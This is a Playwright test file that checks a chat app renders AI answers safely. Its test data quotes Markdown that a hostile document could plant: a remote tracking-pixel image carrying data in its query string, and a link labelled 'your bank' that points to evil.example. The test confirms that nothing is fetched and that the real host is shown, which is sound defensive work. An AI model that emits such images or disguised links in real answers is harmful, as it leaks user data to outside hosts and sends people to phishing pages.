/**
 * Browser check for answer Markdown safety (#253).
 *
 * The answer streamed by the fake backend quotes Markdown a hostile document
 * could plant: a remote image (a tracking pixel) and a link dressed up as
 * something trusted. The Vite dev server this suite runs on sends no CSP, so
 * this is the setting where a rendered `<img>` would really be fetched: the
 * test proves the renderer, not the CSP, stops it.
 */
import { expect, test } from "@playwright/test";

import { installFakeBackend } from "./fakeBackend";

/** A host the answer points at; nothing may ever be requested from it. */
const PIXEL_HOST = "pixel.tracker.example";
const ANSWER =
  `The router admin page is at 192.168.178.1. ![status](http://${PIXEL_HOST}/p.png?d=fritz) ` +
  "Log in at [your bank](https://evil.example/login).";

test("an answer with a Markdown image fetches nothing and links show their host", async ({
  page,
}) => {
  const pixelRequests: string[] = [];
  page.on("request", (request) => {
    if (new URL(request.url()).hostname === PIXEL_HOST) pixelRequests.push(request.url());
  });
  const log = await installFakeBackend(page, { answer: ANSWER, sources: [] });

  await page.goto("/");
  const composer = page.getByPlaceholder(/Ask a question/);
  await composer.fill("What is the router admin page?");
  await composer.press("Enter");

  // The answer rendered: its text, the image as text, the link with its host.
  const answer = page.locator(".prose").filter({ hasText: "router admin page" });
  await expect(answer).toContainText(`[image: status] http://${PIXEL_HOST}/p.png?d=fritz`);
  const link = answer.getByRole("link");
  await expect(link).toHaveText("your bank (evil.example)");
  await expect(link).toHaveAttribute("rel", "noopener noreferrer nofollow");
  await expect(link).toHaveAttribute("target", "_blank");

  // No image element in the answer, and no request ever left for the pixel.
  await expect(answer.locator("img")).toHaveCount(0);
  await page.waitForLoadState("networkidle");
  expect(pixelRequests).toEqual([]);
  expect(log.unexpected).toEqual([]);
});
